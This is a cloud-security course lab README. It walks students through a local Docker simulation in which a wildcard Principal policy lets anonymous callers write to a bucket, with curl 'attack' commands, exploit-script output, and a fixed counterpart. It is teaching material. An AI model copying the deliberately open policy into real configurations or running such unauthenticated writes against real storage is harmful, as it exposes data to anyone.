# {{ slot_label }} — IAM Policy Evaluation (Privilege Escalation)

**Topic (source):** Shinya's own troubleshooting notes for AWS Academy Cloud Security
Foundations Lab 3.1 ("devuser can't download/upload; assuming BucketsAccessRole partially
fixes it; bucket3's resource policy is the real question"), described here in our own words —
**not** copied from any AWS Academy file. **Kind:** LAB.
**Concepts:** identity-based vs. resource-based IAM policies, policy evaluation order, least
privilege, wildcard `Principal` misconfiguration · **Analogous CWE:** CWE-284 (Improper Access
Control), CWE-668 (Exposure of Resource to Wrong Sphere).

## ✅ This lesson — what to do
1. **Week 11** — study Security Foundations Modules 1–2. In class, practise tracing users,
   roles, trust and policy decisions using the Module 3 introduction supplied by the instructor.
   Preview Local 06, but do not answer it yet.
2. **Week 12** — first complete AWS Academy Lab 3.1, *Using Resource-Based Policies to Secure an S3
   Bucket*. Open it from Module 3 of your **AWS Academy Cloud Security Foundations** course.
3. **Local 06 (60–90 min, start in Week 12 and finish at home)** — do only the part for your room:
   - **C5R1 — Part 2 (AIR-Sec):** a small local simulation of the same IAM ideas. You need Docker
     Desktop working on your own computer, but no AWS account. Follow **Step-by-step** below
     (kickoff: `docker compose up -d --build`), then answer 2b and 2c.
   - **C5R2 — Part 1 (Conventional):** five short answers. You do not need Docker.
4. **Submit by Mon 1 Feb 2027, 23:59** — fill in the **Local06 Answer Sheet** copy in Classroom →
   see [SUBMISSION.md](../../SUBMISSION.md).

## Objectives
- Explain why a caller with **no identity-based grant at all** can still access a resource,
  purely because of that resource's **own** resource-based policy.
- Explain why this simulation's **unconditioned wildcard `Principal`** grants bucket3 access
  to every caller, including one that never assumed a role. On real AWS, Conditions, explicit
  Deny and S3 Block Public Access can narrow or block a wildcard statement.
- Explain the fixed policy's two least-privilege changes: **scope `Principal`** to the intended
  role and **remove `put`** from bucket3's actions. Compare the allowed legitimate requests too.

## Real AWS guardrails for the worksheet

An Allow statement needs its `Principal`, `Action`, `Resource` and any `Condition` to match.
`Principal: "*"` names everyone, but a condition can narrow who actually receives that Allow.
For example, `IpAddress` on `aws:SourceIp` with the value `203.0.113.0/24` matches only a
request that comes from a public IP address in that range; a request from any other address does
not receive that Allow.
An applicable explicit Deny overrides an Allow. S3 Block Public Access may reject or ignore
public bucket-policy access even when a policy appears to allow it. Our local policy engine
does not model Conditions, explicit Deny or Block Public Access.

## 🪣 Signature exercise — "Assume the Wrong Role"
Two Flask targets, same endpoints, with two policy fields changed on `bucket3`:

| Service | Port | `bucket3` resource policy | Anonymous (no role assumed) can `PUT bucket3`? |
|---|---|---|---|
| `vulnerable_app.py` | `:8107` | `Principal: "*"`, actions `[get, put]` | **Yes** |
| `fixed_app.py` | `:8108` | `Principal: "BucketsAccessRole"`, actions `[get]` only | **No** |

**Why it's exciting:** you don't even need to steal credentials or assume a role — the bucket's
own policy hands write access to *anyone who asks*, no authentication required at all.

1. **Baseline:** `POST /assume-role {"role": "BucketsAccessRole"}` → token. Confirm this role
   can `PUT bucket2` (its resource policy explicitly allows it) but **cannot** `PUT bucket1`
   (bucket1's policy is get-only).
2. **The real question:** try `PUT /bucket/bucket3/object/<name>` **without any
   `Authorization` header at all** — no assumed role, no identity policy, nothing.
3. On `:8107` (vulnerable) this succeeds and returns the flag — the resource policy's
   `Principal: "*"` doesn't check *who* is calling.
4. **Confirm the fixed policy:** the identical anonymous `PUT` against `:8108` is rejected
   (`403`) — and so is the *same* `PUT` from a `BucketsAccessRole` token, because fixed bucket3
   is get-only. The fixed app changes both `Principal` and `actions`; this comparison alone
   cannot isolate which change caused the `PUT` denial. Check that intended access still works:
   the role can still `PUT bucket2`, while `GET bucket3` passes authorization (and returns
   `404 NoSuchKey` when there is no object).

## Step-by-step (copy these commands)
**First, get this lab onto your computer.** You need your own copy of the course files. You download them once, then update them each
time. Open a terminal (Terminal on macOS or Linux, **Git Bash** on Windows) and do
A, B and C in order. You installed Git in the Week 01 setup; if `git` is "not found", do that
setup first.

A. **Download the course files (first time only).** Skip this if you already did it in Week 01.
   ```bash
   cd ~
   git clone https://github.com/nutthakorn7/cloud-infrastructure-security.git
   ```
   You should see `Cloning into 'cloud-infrastructure-security'...` and no error. If it says
   `already exists`, you have the files already: go on to B.

B. **Get the newest version (every time).** The course files change during the term, so do this
   even if you downloaded them last week. Your answers stay in Classroom; update the repo before each lab.
   ```bash
   cd ~/cloud-infrastructure-security
   git pull
   ```
   You should see `Already up to date.` or a list of changed files. If you see
   `No such file or directory`, your copy is in another folder: do A to make a new one here. If you
   see `Your local changes to the following files would be overwritten`, stop and ask the
   instructor for help syncing your copy. Do not discard your local changes blindly.

C. **Go into this lab's folder and check it.**
   ```bash
   cd {{ labpath }}
   ls
   ```
   You should see `README.md`, `worksheet.md` and `docker-compose.yml` among the files. Every
   command below runs from this folder. If you open a new terminal later, do B and C again first.

Run these in a terminal inside this lab folder: Terminal on macOS or Linux, or **Git Bash** on
Windows (it comes with Git). Each step says what you should see. Do them in order: a role token
works only on the app that gave it to you, and only until that app restarts.

0. **No private setup:** this public lab runs without a personal `.env` or an instructor message.
   The `flag` field is a shared demonstration marker, not proof of identity. Submit the complete
   request and vulnerable/fixed responses plus your explanation.

1. **Start both apps.** The first run downloads and builds the image, so it can take a few
   minutes.
   ```bash
   docker compose up -d --build
   ```
   When it finishes, wait about 10 seconds for the apps to start.
2. **Check that both apps are running.** If you see only `HTTP 000`, the apps are still starting:
   wait a few seconds and run the command again.
   ```bash
   curl -s -w 'HTTP %{http_code}\n' http://localhost:8107/ping
   curl -s -w 'HTTP %{http_code}\n' http://localhost:8108/ping
   ```
   You should see `{"mode":"vulnerable","status":"ok"}` and then `{"mode":"fixed","status":"ok"}`,
   each followed by `HTTP 200`.
3. **Assume `BucketsAccessRole` on the vulnerable app.** The first line saves the role's token in
   a shell variable called `TOKEN`; the second shows it.
   ```bash
   TOKEN=$(curl -s -X POST http://localhost:8107/assume-role -H 'Content-Type: application/json' -d '{"role": "BucketsAccessRole"}' | sed -E 's/.*"token":"([0-9a-f]+)".*/\1/')
   echo "$TOKEN"
   ```
   You should see a token of 32 letters and digits, such as `9976653199843e79ae27f7405440b034`
   (yours will be different). If it prints nothing, the app was not ready: run both lines again.
4. **Normal use: the role can write to bucket2**, because bucket2's resource policy allows it. The
   `Authorization` header is in double quotes on purpose, so the shell puts your token in.
   ```bash
   curl -s -w 'HTTP %{http_code}\n' -X PUT http://localhost:8107/bucket/bucket2/object/hello.txt -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' -d '{"content": "hello"}'
   ```
   You should see `"principal":"BucketsAccessRole","status":"uploaded"` and `HTTP 200`.
5. **The role cannot write to bucket1**, because bucket1's resource policy allows reading only.
   ```bash
   curl -s -w 'HTTP %{http_code}\n' -X PUT http://localhost:8107/bucket/bucket1/object/hello.txt -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' -d '{"content": "hello"}'
   ```
   You should see `{"bucket":"bucket1","error":"AccessDenied","principal":"BucketsAccessRole"}`
   and `HTTP 403`.
6. **The attack:** write to bucket3 on the vulnerable app with **no** `Authorization` header: no
   role, no token, nothing.
   ```bash
   curl -s -w 'HTTP %{http_code}\n' -X PUT http://localhost:8107/bucket/bucket3/object/note.txt -H 'Content-Type: application/json' -d '{"content": "anyone can write here"}'
   ```
   You should see `"principal":"anonymous"`, `"status":"uploaded"`, `"flag":"FLAG{...}"` and
   `HTTP 200`. Record the full response in the worksheet, together with the whole `curl`
   command you sent.
7. **The same attack on the fixed app:**
   ```bash
   curl -s -w 'HTTP %{http_code}\n' -X PUT http://localhost:8108/bucket/bucket3/object/note.txt -H 'Content-Type: application/json' -d '{"content": "anyone can write here"}'
   ```
   You should see `{"bucket":"bucket3","error":"AccessDenied","principal":"anonymous"}` and
   `HTTP 403`, with no flag.
8. **Even the real role cannot write to bucket3 on the fixed app**, because the fixed bucket3
   policy names only `BucketsAccessRole` and allows reading only. A token from step 3 works only on
   the vulnerable app, so get one from the fixed app first:
   ```bash
   TOKEN2=$(curl -s -X POST http://localhost:8108/assume-role -H 'Content-Type: application/json' -d '{"role": "BucketsAccessRole"}' | sed -E 's/.*"token":"([0-9a-f]+)".*/\1/')
   curl -s -w 'HTTP %{http_code}\n' -X PUT http://localhost:8108/bucket/bucket3/object/note.txt -H "Authorization: Bearer $TOKEN2" -H 'Content-Type: application/json' -d '{"content": "anyone can write here"}'
   ```
   You should see `{"bucket":"bucket3","error":"AccessDenied","principal":"BucketsAccessRole"}`
   and `HTTP 403`.
   Check that the role still has its intended permissions on the fixed app:
   ```bash
   curl -s -w 'HTTP %{http_code}\n' -X PUT http://localhost:8108/bucket/bucket2/object/hello.txt -H "Authorization: Bearer $TOKEN2" -H 'Content-Type: application/json' -d '{"content": "hello"}'
   curl -s -w 'HTTP %{http_code}\n' http://localhost:8108/bucket/bucket3/object/note.txt -H "Authorization: Bearer $TOKEN2"
   ```
   The first request returns `200` and `"status":"uploaded"`. The second returns `404`
   and `"error":"NoSuchKey"` because the role is authorized to read bucket3 but there is
   no object there; an access denial would return `403` instead.
9. **Stop the apps when you finish.**
   ```bash
   docker compose down
   ```

If a step doesn't match, check that Docker Desktop is running and that you are in this lab folder,
then write a private comment on Local 06 in Classroom.

## Run it
```bash
cd {{ labpath }}
docker compose up -d --build  # vulnerable_app.py on :8107, fixed_app.py on :8108
python3 -m pip install requests          # once, on the host
python3 exploit.py
```
`exploit.py` runs the main checks in one go (an optional self-check, not a replacement for the
steps above; the Step-by-step needs no Python). Expect two `PASS` lines and exit `0`: an
anonymous write to bucket3 + flag on `:8107`, a rejected anonymous write (no flag) on `:8108`.

**Verified (2026-11-04):** The "get this lab" commands (A, B and C) were run as written on 2026-11-08, in bash and in zsh, on a fresh clone. `docker compose up -d --build` was run on this machine (macOS) and
every command in Step-by-step was run as written, in bash and in zsh (the macOS default shell).
Windows Git Bash was not tested. The optional environment override was tested; the public default is a shared marker. `exploit.py` then ran from the host against the published
ports. Real captured output, flag value masked:
```
=== VULNERABLE (bucket3 Principal = '*') (http://localhost:8107) ===
[*] BucketsAccessRole GET bucket1 (no such key yet) -> 404 {'error': 'NoSuchKey'}
[*] BucketsAccessRole PUT bucket2 (resource policy allows it) -> 200 {..., 'status': 'uploaded'}
[*] BucketsAccessRole PUT bucket3 (with role assumed)         -> 200 {..., 'flag': 'FLAG{...}'}
[*] anonymous (no role assumed) PUT bucket3                  -> 200 {..., 'flag': 'FLAG{...}'}
PASS: anonymous caller wrote to bucket3 on the vulnerable app, flag = FLAG{...}

=== FIXED (bucket3 scoped to BucketsAccessRole, get-only) (http://localhost:8108) ===
[*] BucketsAccessRole GET bucket1 (no such key yet) -> 404 {'error': 'NoSuchKey'}
[*] BucketsAccessRole PUT bucket2 (resource policy allows it) -> 200 {..., 'status': 'uploaded'}
[*] BucketsAccessRole PUT bucket3 (with role assumed)         -> 403 {'error': 'AccessDenied', ...}
[*] anonymous (no role assumed) PUT bucket3                  -> 403 {'error': 'AccessDenied', ...}
PASS: anonymous caller correctly REJECTED on the fixed app (403), no flag
```
Exit code `0`. Negative controls confirmed separately: `devuser`/anonymous callers get `403` on
`bucket1` (no matching resource or identity policy); an unknown bucket name returns `403`, not a
crash.

**Shared demonstration marker.** No personal `.env` or individual flag is required. Any
`flag` printed by this simulation is a public example marker; it does not identify the student
and is not graded by itself. Submit the exact request or command, the complete relevant
vulnerable and fixed responses, and your own explanation of the security effect. The instructor
may ask you to reproduce and explain the result live. Do not use real credentials in evidence.

## Deliverable
**C5R1 (Part 2):** the whole `curl` command you sent, the complete responses of both apps (HTTP code
and body), and your 2b and 2c answers. **C5R2 (Part 1):** your five short answers.
You may answer in Thai or English. Write your answers on the
**Local06 Answer Sheet** copy in Classroom and click Turn in (no PDF needed). Full tasks:
`worksheet.md`.

## References
- AWS IAM documentation — *Identity-based policies and resource-based policies*, *Policy
  evaluation logic* (publicly available, general concept — no AWS Academy file used or copied).
- AWS S3 documentation — *Bucket policy examples*, specifically why `"Principal": "*"` should
  almost always be paired with a `Condition` block or avoided entirely.
